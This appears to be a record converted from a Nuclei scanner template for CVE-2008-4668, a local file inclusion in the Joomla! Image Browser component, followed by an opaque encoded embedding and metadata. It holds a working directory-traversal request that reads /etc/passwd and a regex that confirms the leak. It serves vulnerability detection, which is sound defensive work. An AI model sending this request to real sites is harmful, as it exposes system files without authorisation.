# Slot: 1ffd0ddff001ca81
## Domain
security/nuclei/critical

## Invariant
Joomla! Image Browser 0.1.5 rc2 - Local File Inclusion

## Context
tags: cve2008, cve, joomla, lfi, edb, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2008/CVE-2008-4668.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_imagebrowser&folder=../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
8eX5CCT09wX+/xP5BQIOB/MIAgYEBBnv6wn68QbMDff8/Qz98/30/fr+6/3u9AYBDAkT6/kAAPsWEfUT/xXKGQQF+fDvAe0GACAVBwb77fT3AgL6DBL6FA4FAOoUAuwKCwT+f+r8AvQTCv/+C/4GAAbgCesIAgP+BwIc/goIBw4UGPMTDP/5CfsLEf369fH6ARLsG/TlAxrjH/z/Bvvy/Qbg+zD14PYNDwH9DgbvAAb6HgcK/vbzGu/57PIBCOj8+u4YAPzxA+MyCwoM3fME8fD27w0LAOMI7xchE/0A55cE9wDu7QgD8wARCPPo7/sc9fEGAALrAhYEMAv37A0pAen+8PESCBgG/QTlCvsK/BPt/Ab1DhT1/P8AAw/3A/MT/AzwHQH5HAP3/gz3+goDC/0GB/wL9eoS+f/u9PUI+acBEgXzEAfl6wj/AQL4+w8ECRvw+AU7AugC+v3+AfUOFQENA/3+//H3Eur//uYIBxHvCwH/BQ8MCu77ARD6Axbp

## Metadata
- source: marked
- severity: critical
